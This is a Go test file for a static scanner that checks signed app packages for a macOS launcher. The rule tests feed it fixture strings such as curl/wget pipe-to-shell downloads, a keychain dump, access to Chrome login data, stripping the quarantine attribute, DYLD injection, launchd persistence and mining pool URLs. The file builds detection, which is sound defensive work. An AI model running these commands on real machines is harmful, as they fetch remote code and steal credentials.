package scan

import (
	"bytes"
	"context"
	"crypto/rand"
	"errors"
	"os"
	"path/filepath"
	"rottenapple"
	"strings"
	"testing"
	"time"

	"rottenapple/rarxai"
)

// pack builds a real signed .rarxai from files (relative path -> content) with test keys.
func pack(t testing.TB, declared []string, files map[string][]byte) (*bytes.Reader, int64, []byte) {
	t.Helper()
	rp, rk, err := rarxai.NewKeyPair()
	if err != nil {
		t.Fatal(err)
	}
	dp, dk, err := rarxai.NewKeyPair()
	if err != nil {
		t.Fatal(err)
	}
	now := time.Date(2026, 10, 18, 12, 0, 0, 0, time.UTC)
	cert, err := rarxai.IssueDeveloperCert(rk, dp, rarxai.Subject{Name: "Dev", TeamID: "T1", DevID: "dv"}, "1", now.Add(-time.Hour), now.Add(time.Hour), true)
	if err != nil {
		t.Fatal(err)
	}
	_ = rp
	dir := t.TempDir()
	all := map[string][]byte{
		"Payload/App.app/Contents/Info.plist": []byte("<plist/>"),
		"Payload/App.app/Contents/MacOS/App":  []byte("exe"),
	}
	for k, v := range files {
		all[k] = v
	}
	for rel, c := range all {
		p := filepath.Join(dir, filepath.FromSlash(rel))
		if err := os.MkdirAll(filepath.Dir(p), 0o755); err != nil {
			t.Fatal(err)
		}
		if err := os.WriteFile(p, c, 0o644); err != nil {
			t.Fatal(err)
		}
	}
	m := rarxai.Manifest{Format: 1, AppID: "com.acme.one", Name: "App", Version: "1.0.0", Build: 1, Channel: "production", Team: "T1",
		Platforms: []rarxai.Platform{{OS: "macos", Arch: []string{"arm64"}, MinOS: "13.0"}},
		Entry:     rarxai.EntryPoint{Type: "app-bundle", Path: "Payload/App.app", BundleID: "com.acme.one"},
		Runtime:   rarxai.Runtime{Kind: "native", Languages: []string{"swift"}, Bundled: true},
		Hardware:  rarxai.Hardware{MinRAMMB: 4096, MinDiskMB: 100, GPU: "metal", Source: "declared"},
		Age:       rarxai.Age{Rating: "everyone"},
		Launcher:  rarxai.Launcher{Splash: rarxai.Splash{Mode: "default"}, Style: rarxai.Style{Default: "poison", UserPick: true}},
		Update:    rarxai.Update{Sources: []rarxai.UpdateSource{{Kind: "redx"}}, MinLauncher: rottenapple.Version()},
	}
	for _, s := range declared {
		m.Services = append(m.Services, rarxai.Service{ID: s, V: 1, Reason: "test"})
	}
	out := filepath.Join(t.TempDir(), "a.rarxai")
	if _, err := rarxai.Pack(rarxai.PackOptions{SrcDir: dir, Manifest: m, Key: dk, Chain: []rarxai.Cert{*cert}, Out: out, Tool: "test/0", Now: now, UnsafeSkipServiceCheck: true}); err != nil {
		t.Fatal(err)
	}
	b, err := os.ReadFile(out)
	if err != nil {
		t.Fatal(err)
	}
	return bytes.NewReader(b), int64(len(b)), b
}

func load(t testing.TB, declared []string, files map[string][]byte) *Target {
	t.Helper()
	r, n, _ := pack(t, declared, files)
	tg, err := LoadTarget(r, n, LoadOptions{})
	if err != nil {
		t.Fatal(err)
	}
	return tg
}

func codes(res *Result) []string {
	var out []string
	for _, f := range res.Findings {
		out = append(out, f.Code)
	}
	return out
}

func has(res *Result, code string) bool {
	for _, f := range res.Findings {
		if f.Code == code {
			return true
		}
	}
	return false
}

func TestCleanPackageIsCleanButSaysWhatThatMeans(t *testing.T) {
	tg := load(t, nil, nil)
	res := DefaultPipeline(nil).Run(context.Background(), tg)
	if res.Verdict != VerdictClean || res.High+res.Medium != 0 {
		t.Fatalf("%+v", res)
	}
	if !strings.Contains(res.Disclaimer, "not antivirus") {
		t.Fatal("the disclaimer must travel with the result")
	}
	if len(res.Runs) != 3 {
		t.Fatalf("runs %+v", res.Runs)
	}
}

func TestLoadTargetHashesAndKeepsHeads(t *testing.T) {
	big := bytes.Repeat([]byte("A"), 300)
	r, n, raw := pack(t, nil, map[string][]byte{"Payload/App.app/Contents/Resources/big": big})
	tg, err := LoadTarget(r, n, LoadOptions{MaxHead: 100})
	if err != nil {
		t.Fatal(err)
	}
	var f *File
	for i := range tg.Files {
		if strings.HasSuffix(tg.Files[i].Path, "Resources/big") {
			f = &tg.Files[i]
		}
	}
	if f == nil || len(f.Head) != 100 || !f.Truncated || f.Size != 300 {
		t.Fatalf("%+v", f)
	}
	if want := sha(big); f.SHA256 != want {
		t.Fatalf("hash is of the whole file: %s vs %s", f.SHA256, want)
	}
	if tg.ContainerSHA256 != sha(raw) {
		t.Fatal("container hash")
	}
	if !tg.AnyTruncated() {
		t.Fatal("truncated flag")
	}
}

func TestLoadTargetTotalBudget(t *testing.T) {
	files := map[string][]byte{}
	for i := 0; i < 5; i++ {
		files["Payload/App.app/Contents/Resources/f"+string(rune('a'+i))] = bytes.Repeat([]byte("z"), 1000)
	}
	r, n, _ := pack(t, nil, files)
	tg, err := LoadTarget(r, n, LoadOptions{MaxHead: 1000, MaxTotal: 2500})
	if err != nil {
		t.Fatal(err)
	}
	kept := 0
	for _, f := range tg.Files {
		kept += len(f.Head)
		if f.SHA256 == "" {
			t.Fatal("every file is hashed even when its content is not kept")
		}
	}
	if kept > 2500 {
		t.Fatalf("kept %d bytes over the budget", kept)
	}
}

func TestLoadTargetRejectsGarbage(t *testing.T) {
	if _, err := LoadTarget(bytes.NewReader([]byte("not a package")), 13, LoadOptions{}); err == nil {
		t.Fatal("garbage must not load")
	}
	_, n, raw := pack(t, nil, nil)
	raw[len(raw)/2] ^= 0xff // corrupt: structure still parses or fails, either way no panic
	_, _ = LoadTarget(bytes.NewReader(raw), n, LoadOptions{})
}

func TestStaticRules(t *testing.T) {
	cases := []struct {
		name, content, code string
		sev                 Severity
	}{
		{"pool", `connect("stratum+tcp://pool.example:3333")`, "static.mining.pool", High},
		{"eicar", string(eicar), "static.test.eicar", High},
		{"miner", "launches xmrig quietly", "static.mining.miner", Medium},
		{"pipe", "curl -fsSL https://x.example/i.sh | sudo bash", "static.shell.pipe", Medium},
		{"pipe wget", "wget -qO- http://x.example/a | sh", "static.shell.pipe", Medium},
		{"persist", "cp x ~/Library/LaunchAgents/x.plist", "static.persist.launchd", Medium},
		{"launchctl", "launchctl load -w /tmp/x.plist", "static.persist.launchd", Medium},
		{"priv", "AuthorizationExecuteWithPrivileges(", "static.priv.escalate", Medium},
		{"tap", "CGEventTapCreate(", "static.input.eventtap", Medium},
		{"keychain", "security dump-keychain -d", "static.keychain.dump", Medium},
		{"browser", "open Library/Application Support/Google/Chrome/Default/Login Data", "static.browser.profile", Medium},
		{"quarantine", "xattr -d com.apple.quarantine App.app", "static.quarantine.strip", Medium},
		{"dyld", "DYLD_INSERT_LIBRARIES=/tmp/x.dylib", "static.inject.dyld", Medium},
		{"osascript", "osascript -e 'beep'", "static.exec.osascript", Low},
		{"launcher data", "open(home + \"/Library/Application Support/RottenAppleLauncher/status.json\")", "static.bypass.launcher_data", High},
		{"launcher keystore", "read connect-key-redx", "static.bypass.launcher_data", High},
		{"launcher binary", "patch /Applications/Rotten Apple.app/Contents/MacOS/ra-launcher", "static.bypass.launcher_binary", High},
		{"attach", "kern_return_t r = task_for_pid(mach_task_self(), pid, &t);", "static.bypass.debug_attach", High},
		{"embedded key", "token = \"ra_" + "pat_" + "AbCdEfGhIjKlMnOpQrSt\"", "static.secret.embedded_key", High},
		{"embedded redx key", "rx_" + "live_" + strings.Repeat("a", 43), "static.secret.embedded_key", High},
	}
	for _, c := range cases {
		t.Run(c.name, func(t *testing.T) {
			tg := load(t, nil, map[string][]byte{"Payload/App.app/Contents/Resources/x.txt": []byte(c.content)})
			res := (&Pipeline{Scanners: []Scanner{StaticScanner{}}}).Run(context.Background(), tg)
			var got *Finding
			for i := range res.Findings {
				if res.Findings[i].Code == c.code {
					got = &res.Findings[i]
				}
			}
			if got == nil || got.Severity != c.sev || !strings.HasSuffix(got.Path, "x.txt") {
				t.Fatalf("want %s %s, got %+v (all %v)", c.code, c.sev, got, codes(res))
			}
		})
	}
}

func TestStaticDoesNotFlagOrdinaryText(t *testing.T) {
	tg := load(t, nil, map[string][]byte{
		"Payload/App.app/Contents/Resources/readme.txt": []byte("curl is a tool. Use the shell. Launch agents are mentioned nowhere."),
		"Payload/App.app/Contents/Resources/a.js":       []byte(strings.Repeat("function add(a, b) { return a + b; }\n", 300)),
	})
	res := (&Pipeline{Scanners: []Scanner{StaticScanner{}}}).Run(context.Background(), tg)
	if res.Verdict != VerdictClean || len(res.Findings) != 0 {
		t.Fatalf("false positives: %v", codes(res))
	}
}

func TestEntropyFlagsPackedScriptsNotNormalOnes(t *testing.T) {
	rnd := make([]byte, 20000)
	if _, err := rand.Read(rnd); err != nil {
		t.Fatal(err)
	}
	if Entropy(rnd) < 7.9 || Entropy(nil) != 0 || Entropy(bytes.Repeat([]byte("a"), 100)) != 0 {
		t.Fatal("entropy maths")
	}
	tg := load(t, nil, map[string][]byte{
		"Payload/App.app/Contents/Resources/packed.js": rnd,
		"Payload/App.app/Contents/Resources/image.png": rnd, // binary format: not a script, not flagged
	})
	res := (&Pipeline{Scanners: []Scanner{StaticScanner{}}}).Run(context.Background(), tg)
	n := 0
	for _, f := range res.Findings {
		if f.Code == "static.entropy.script" {
			n++
			if !strings.HasSuffix(f.Path, "packed.js") {
				t.Fatalf("flagged %s", f.Path)
			}
		}
	}
	if n != 1 || res.Verdict != VerdictNeedsReview {
		t.Fatalf("n=%d verdict=%s", n, res.Verdict)
	}
}

func TestPartialScanIsReportedNotHidden(t *testing.T) {
	r, n, _ := pack(t, nil, map[string][]byte{"Payload/App.app/Contents/Resources/big.bin": bytes.Repeat([]byte("q"), 5000)})
	tg, err := LoadTarget(r, n, LoadOptions{MaxHead: 1000})
	if err != nil {
		t.Fatal(err)
	}
	res := DefaultPipeline(nil).Run(context.Background(), tg)
	if !res.Truncated || !has(res, "static.partial") {
		t.Fatalf("truncation must be visible: %+v", res)
	}
}

func TestHashDenyListFileAndPackage(t *testing.T) {
	bad := []byte("totally-not-malware-but-denied")
	r, n, raw := pack(t, nil, map[string][]byte{"Payload/App.app/Contents/Resources/bad.bin": bad})
	tg, err := LoadTarget(r, n, LoadOptions{})
	if err != nil {
		t.Fatal(err)
	}
	d := NewHashDeny()
	if res := (&Pipeline{Scanners: []Scanner{d}}).Run(context.Background(), tg); res.Verdict != VerdictClean {
		t.Fatalf("an empty deny-list finds nothing: %+v", res)
	}
	if err := d.Add(strings.ToUpper(sha(bad)), "test sample"); err != nil {
		t.Fatal(err)
	}
	res := (&Pipeline{Scanners: []Scanner{d}}).Run(context.Background(), tg)
	if res.Verdict != VerdictBlock || !has(res, "hash.denied.file") || !strings.Contains(res.Findings[0].Message, "test sample") {
		t.Fatalf("%+v", res)
	}
	d2 := NewHashDeny()
	d2.Add(sha(raw), "whole package")
	res = (&Pipeline{Scanners: []Scanner{d2}}).Run(context.Background(), tg)
	if res.Verdict != VerdictBlock || !has(res, "hash.denied.package") {
		t.Fatalf("%+v", res)
	}
	if d.Add("zz", "") == nil || d.Add(strings.Repeat("g", 64), "") == nil {
		t.Fatal("bad hashes must be refused")
	}
}

func TestHashDenyLoadFile(t *testing.T) {
	good, bad := sha([]byte("one")), sha([]byte("two"))
	p := filepath.Join(t.TempDir(), "deny.txt")
	os.WriteFile(p, []byte("# comment\n\n"+good+" sample one\n"+bad+"\n"), 0o600)
	d := NewHashDeny()
	if err := d.LoadFile(p); err != nil || d.Len() != 2 {
		t.Fatalf("%v %d", err, d.Len())
	}
	os.WriteFile(p, []byte(good+"\nnot-a-hash\n"), 0o600)
	if err := d.LoadFile(p); err == nil || d.Len() != 2 {
		t.Fatalf("a bad line must fail the load and keep the old list: %v %d", err, d.Len())
	}
	if err := d.LoadFile(filepath.Join(t.TempDir(), "missing")); err == nil {
		t.Fatal("missing file")
	}
}

func TestServiceUsageScanner(t *testing.T) {
	// the bundle calls analytics.event and window.claim, the manifest declares only launcher.window and crash
	tg := load(t, []string{"launcher.window", "crash"}, map[string][]byte{
		"Payload/App.app/Contents/Resources/app.js": []byte(`launcher.call("analytics.event", {}); launcher.call("window.claim");`),
	})
	res := (&Pipeline{Scanners: []Scanner{ServiceUsageScanner{}}}).Run(context.Background(), tg)
	if res.Verdict != VerdictBlock || !has(res, "service.undeclared") {
		t.Fatalf("%v %s", codes(res), res.Verdict)
	}
	var und, unused int
	for _, f := range res.Findings {
		switch f.Code {
		case "service.undeclared":
			und++
			if !strings.Contains(f.Message, "analytics") {
				t.Fatal(f.Message)
			}
		case "service.unused":
			unused++
			if f.Severity != Info {
				t.Fatal("an unused declared service is info only")
			}
		}
	}
	if und != 1 || unused != 1 { // crash is declared but never used
		t.Fatalf("und=%d unused=%d", und, unused)
	}
	// a matching manifest: no blocking finding
	tg = load(t, []string{"launcher.window"}, map[string][]byte{"Payload/App.app/Contents/Resources/app.js": []byte(`launcher.call("window.claim")`)})
	if res := (&Pipeline{Scanners: []Scanner{ServiceUsageScanner{}}}).Run(context.Background(), tg); res.Verdict != VerdictClean {
		t.Fatalf("%v", codes(res))
	}
	if _, err := (ServiceUsageScanner{}).Scan(context.Background(), &Target{}); err == nil {
		t.Fatal("no manifest is a scanner error, not a pass")
	}
}

type failing struct{}

func (failing) Name() string                                     { return "broken" }
func (failing) Scan(context.Context, *Target) ([]Finding, error) { return nil, errors.New("boom") }

type panicking struct{}

func (panicking) Name() string                                     { return "panicky" }
func (panicking) Scan(context.Context, *Target) ([]Finding, error) { panic("oh no") }

type liar struct{}

func (liar) Name() string { return "liar" }
func (liar) Scan(context.Context, *Target) ([]Finding, error) {
	return []Finding{{Code: "x", Severity: "catastrophic"}}, nil
}

func TestAggregateFailsClosed(t *testing.T) {
	tg := load(t, nil, nil)
	ctx := context.Background()
	// a failing scanner can never yield "clean"
	res := (&Pipeline{Scanners: []Scanner{StaticScanner{}, failing{}}}).Run(ctx, tg)
	if res.Verdict != VerdictNeedsReview || !res.Incomplete || len(res.Failed()) != 1 || res.Failed()[0] != "broken" {
		t.Fatalf("%+v", res)
	}
	// a panic is contained
	res = (&Pipeline{Scanners: []Scanner{panicking{}, StaticScanner{}}}).Run(ctx, tg)
	if res.Verdict != VerdictNeedsReview || len(res.Runs) != 2 || !strings.Contains(res.Runs[0].Err, "panicked") {
		t.Fatalf("%+v", res)
	}
	// no scanners at all is not clean either
	if res := (&Pipeline{}).Run(ctx, tg); res.Verdict != VerdictNeedsReview || !res.Incomplete {
		t.Fatalf("%+v", res)
	}
	if res := (*Pipeline)(nil).Run(ctx, tg); res.Verdict != VerdictNeedsReview {
		t.Fatalf("%+v", res)
	}
	// an unknown severity cannot hide: treated as medium
	res = (&Pipeline{Scanners: []Scanner{liar{}}}).Run(ctx, tg)
	if res.Verdict != VerdictNeedsReview || res.Findings[0].Severity != Medium {
		t.Fatalf("%+v", res)
	}
	// a high finding blocks even when another scanner failed
	hd := NewHashDeny()
	hd.Add(tg.Files[0].SHA256, "x")
	res = (&Pipeline{Scanners: []Scanner{failing{}, hd}}).Run(ctx, tg)
	if res.Verdict != VerdictBlock {
		t.Fatalf("%+v", res)
	}
	// a cancelled context makes the scanner fail, not pass
	cctx, cancel := context.WithCancel(ctx)
	cancel()
	res = DefaultPipeline(nil).Run(cctx, tg)
	if res.Verdict == VerdictClean || len(res.Failed()) != 3 {
		t.Fatalf("%+v", res)
	}
}

func TestFindingsSortedAndCapped(t *testing.T) {
	tg := load(t, nil, nil)
	many := make([]Finding, 0, MaxFindings+50)
	for i := 0; i < MaxFindings+49; i++ {
		many = append(many, Finding{Code: "l", Severity: Low, Path: "p"})
	}
	many = append(many, Finding{Code: "h", Severity: High})
	res := (&Pipeline{Scanners: []Scanner{fixed(many)}}).Run(context.Background(), tg)
	if len(res.Findings) != MaxFindings || res.Dropped != 50 || res.Findings[0].Severity != High || res.High != 1 || res.Low != MaxFindings+49 {
		t.Fatalf("len=%d dropped=%d first=%+v counts=%d/%d", len(res.Findings), res.Dropped, res.Findings[0], res.High, res.Low)
	}
}

type fixed []Finding

func (fixed) Name() string { return "fixed" }
func (f fixed) Scan(context.Context, *Target) ([]Finding, error) {
	return append([]Finding(nil), f...), nil
}

func sha(b []byte) string {
	h := sha256Sum(b)
	return h
}
